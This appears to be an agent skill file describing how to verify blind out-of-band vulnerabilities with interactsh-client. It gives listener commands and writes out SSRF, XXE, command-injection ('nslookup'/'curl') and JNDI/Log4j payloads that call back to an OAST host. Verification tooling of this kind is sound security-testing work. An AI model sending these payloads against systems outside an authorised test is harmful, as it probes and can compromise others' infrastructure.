---
name: oob-interactsh
description: "Invoke this skill to detect and prove blind out-of-band (OOB/OAST) vulnerabilities such as Blind SSRF, Blind XXE, Blind RCE, Blind SSTI, Blind XSS, and DNS/HTTP exfiltration using interactsh-client."
---

# oob-interactsh: Out-of-Band (OAST) Vulnerability Verification

Use `interactsh-client` whenever a vulnerability does not reflect its output in the immediate HTTP response (Blind SSRF, Blind XXE, Blind Command Injection, Blind SSTI, asynchronous webhooks, PDF/image renderers, email/header injection).

## Standard Workflow

### 1. Start a Short-Lived Callback Listener & Capture the OAST Domain
Run `interactsh-client` in the background logging JSON interactions to a task-local file:

```bash
OOB_LOG="/tmp/oob_${RANDOM}.jsonl"
interactsh-client -json -o "$OOB_LOG" -poll-interval 2 > /tmp/oob_meta.txt 2>&1 &
OOB_PID=$!
sleep 3
OOB_HOST=$(grep -Eo '[a-z0-9]{20,}\.[a-z0-9.-]+' /tmp/oob_meta.txt | head -n 1)
echo "OOB_HOST=$OOB_HOST"
```

### 2. Inject Correlated Payloads Through LARVA's Recording Proxy
Always tag the subdomain label with a unique probe ID so every callback maps unambiguously back to one HTTP request:

- **Blind SSRF / Webhook / PDF renderer:**
  `http://ssrf-probe1.${OOB_HOST}/larva`
- **Blind XXE:**
  `<!DOCTYPE x [ <!ENTITY % dtd SYSTEM "http://xxe-probe1.${OOB_HOST}/x.dtd"> %dtd; ]>`
- **Blind OS Command Injection (benign DNS lookup only):**
  `nslookup rce-probe1.${OOB_HOST}` or `curl -s http://rce-probe1.${OOB_HOST}/ok`
- **Blind SSTI / Log4j / JNDI:**
  `${jndi:dns://jndi-probe1.${OOB_HOST}/a}`

### 3. Poll & Verify Callback Proof
Wait 5–10 seconds for asynchronous workers, inspect `$OOB_LOG`, and stop the listener cleanly:

```bash
sleep 6
cat "$OOB_LOG"
kill "$OOB_PID" 2>/dev/null || true
```

## Evidence Requirements
1. Never claim a blind finding without a **matching correlation token** (e.g. `ssrf-probe1.<oast>`) and source IP / timestamp from `$OOB_LOG`.
2. Distinguish **DNS-only interaction** (proves name resolution / SSRF-like behavior, usually lower PoE) from **HTTP interaction** (proves outbound HTTP fetch, check `User-Agent` and `remote-address` to identify internal cloud/service infrastructure).
3. Always bind the triggering HTTP request from LARVA's traffic store (`proof` role) alongside the sanitized `interactsh-client` JSON interaction record in the finding's evidence.
4. Always clean up background `interactsh-client` processes before finishing an intent.
